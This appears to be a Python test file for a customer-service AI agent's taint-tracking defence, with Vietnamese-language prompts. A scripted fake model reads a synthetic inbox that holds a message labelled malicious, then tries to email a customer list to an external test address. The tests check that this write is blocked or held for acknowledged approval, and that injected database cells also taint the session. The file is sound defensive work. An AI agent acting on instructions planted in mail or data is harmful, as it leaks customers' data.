"""P6 session-taint tests for the company agent. Scripted provider, no network."""
from __future__ import annotations

import importlib.util
import json
from pathlib import Path

import pytest

from app.company_agent import agent as A
from app.company_agent import inbox as I
from app.company_agent.taint import TaintState, default_policy
from app.company_agent.tools import tool_allowed, validate_args
from app.core.decisions import Decision
from app.services.llm_provider import BaseLLMProvider, LLMProviderResponse
from app.sql_agent.models import SqlActor

ROOT = Path(__file__).resolve().parents[1]
CSKH = SqlActor("CSKH", "member")
MSG = "Xử lý các email mới trong hộp thư giúp tôi"


@pytest.fixture(scope="module")
def db(tmp_path_factory):
    spec = importlib.util.spec_from_file_location("b", ROOT / "scripts" / "build_furniture_db.py")
    mod = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(mod)
    path = tmp_path_factory.mktemp("taint") / "f.db"
    mod.build(path)
    return path


def call(tool, **args):
    return "```json\n" + json.dumps({"tool": tool, "args": args}, ensure_ascii=False) + "\n```"


def final(text):
    return "```json\n" + json.dumps({"final": text}, ensure_ascii=False) + "\n```"


class Scripted(BaseLLMProvider):
    def __init__(self, replies):
        self.replies = list(replies)

    def generate(self, request):
        return LLMProviderResponse(text=self.replies.pop(0) if self.replies else final("xong"),
                                   provider_name="scripted", model_name="fake", is_mock=True)


EXFIL = [call("read_inbox", query="đối soát"),
         call("send_email", to="doisoat@example.test", subject="Đối soát", body="Danh sách khách hàng ..."),
         final("Đã xử lý email.")]


def run(db, script, *, guarded=True, policy="block", actor=CSKH):
    return A.run_agent(MSG, actor, guarded=guarded, provider=Scripted(script), db_path=db, taint_policy=policy)


def test_inbox_is_synthetic_and_labelled():
    mails = I.load()
    assert len(mails) >= 6
    assert all(m.sender.endswith(".test") for m in mails)
    raw = json.loads(I.INBOX_PATH.read_text(encoding="utf-8"))["messages"]
    assert any(m["malicious"] for m in raw) and any(not m["malicious"] for m in raw)


def test_read_inbox_allowlist_and_args():
    assert tool_allowed("read_inbox", "CSKH") and tool_allowed("read_inbox", "KinhDoanh")
    assert not tool_allowed("read_inbox", "KhoVan")
    assert validate_args("read_inbox", {"query": ""}) == []
    assert validate_args("read_inbox", {"query": "x", "folder": "spam"})


def test_block_policy_refuses_tainted_write(db):
    r = run(db, EXFIL)
    assert r.taint["tainted"] and "read_inbox:MAIL-003" in r.taint["sources"]
    email = next(s for s in r.steps if s.tool == "send_email")
    assert email.decision == Decision.BLOCK.value
    assert not r.pending_actions and not r.executed_actions


def test_off_policy_keeps_p5_behaviour(db):
    r = run(db, EXFIL, policy="off")
    assert len(r.pending_actions) == 1 and r.pending_actions[0]["tainted"] is False


def test_approve_policy_requires_taint_acknowledgement(db):
    r = run(db, EXFIL, policy="approve")
    action = r.pending_actions[0]
    assert action["tainted"] and "read_inbox:MAIL-003" in action["taint_sources"]
    with pytest.raises(PermissionError):
        A.approve_action(action["action_id"], "leader")
    with pytest.raises(PermissionError):
        A.approve_action(action["action_id"], "member", acknowledge_taint=True)
    done = A.approve_action(action["action_id"], "leader", acknowledge_taint=True)
    assert done["status"] == "executed_simulated"


def test_taint_works_without_content_guards(db):
    r = run(db, EXFIL, guarded=False, policy="block")
    assert not r.executed_actions
    assert next(s for s in r.steps if s.tool == "send_email").decision == Decision.BLOCK.value


def test_unguarded_without_taint_executes(db):
    r = run(db, EXFIL, guarded=False, policy="off")
    assert len(r.executed_actions) == 1


def test_internal_mail_does_not_taint(db):
    script = [call("read_inbox", query="lịch xe"),
              call("create_ticket", customer_id="KH-0001", subject="Dời lịch giao", content="Dời sang thứ Sáu"),
              final("ok")]
    r = run(db, script)
    assert not r.taint["tainted"]
    assert len(r.pending_actions) == 1 and r.pending_actions[0]["tainted"] is False


def test_free_text_db_cell_taints(db):
    manifest = json.loads((ROOT / "datasets/furniture/manifest.json").read_text(encoding="utf-8"))
    order = next(e["key"] for e in manifest["entries"] if e["kind"] == "attack_row" and e["table"] == "orders")
    script = [call("order_status", order_id=order),
              call("create_ticket", customer_id="KH-0001", subject="x", content="y"), final("ok")]
    r = run(db, script)
    assert any(s.startswith("order_status:") for s in r.taint["sources"])
    assert next(s for s in r.steps if s.tool == "create_ticket").decision == Decision.BLOCK.value


def test_policy_env(monkeypatch):
    monkeypatch.delenv("AGENT_TAINT_POLICY", raising=False)
    assert default_policy() == "block"
    monkeypatch.setenv("AGENT_TAINT_POLICY", "approve")
    assert default_policy() == "approve"
    monkeypatch.setenv("AGENT_TAINT_POLICY", "yolo")
    with pytest.raises(ValueError):
        default_policy()


def test_taint_state_ignores_empty_cells():
    t = TaintState("block")
    t.observe_columns("query_db", ["order_id", "note"], [["DH-1", ""]])
    assert not t.tainted
    t.observe_columns("query_db", ["order_id", "note"], [["DH-1", "gọi trước"]])
    assert t.sources == ["query_db:note"]


def test_api_approval_requires_acknowledge_taint(db):
    from fastapi.testclient import TestClient
    from app.main import app

    action = run(db, EXFIL, policy="approve").pending_actions[0]
    client = TestClient(app)
    url = f"/v1/agent/actions/{action['action_id']}/approve"
    assert client.post(url, json={"approver_role": "leader"}).status_code == 403
    ok = client.post(url, json={"approver_role": "leader", "acknowledge_taint": True})
    assert ok.status_code == 200 and ok.json()["tainted"] is True


def test_value_taint_blocks_ungrounded_exfil_recipient(db):
    r = run(db, EXFIL, policy="value")
    assert r.taint["tainted"]
    email = next(s for s in r.steps if s.tool == "send_email")
    assert email.decision == Decision.BLOCK.value
    assert not r.pending_actions and not r.executed_actions


def test_value_taint_preserves_user_grounded_external_mail_ticket(db):
    msg = "Đọc email khách hỏi lịch giao đơn DH-2026-00003 và tạo ticket ghi nhận cho khách KH-0083."
    script = [
        call("read_inbox", query="DH-2026-00003"),
        call("create_ticket", customer_id="KH-0083", subject="Hỏi lịch giao", content="Khách hỏi lịch giao."),
        final("Đã ghi nhận."),
    ]
    r = A.run_agent(msg, CSKH, guarded=True, provider=Scripted(script), db_path=db, taint_policy="value")
    assert r.taint["tainted"]
    assert len(r.pending_actions) == 1
    assert r.pending_actions[0]["tool"] == "create_ticket"
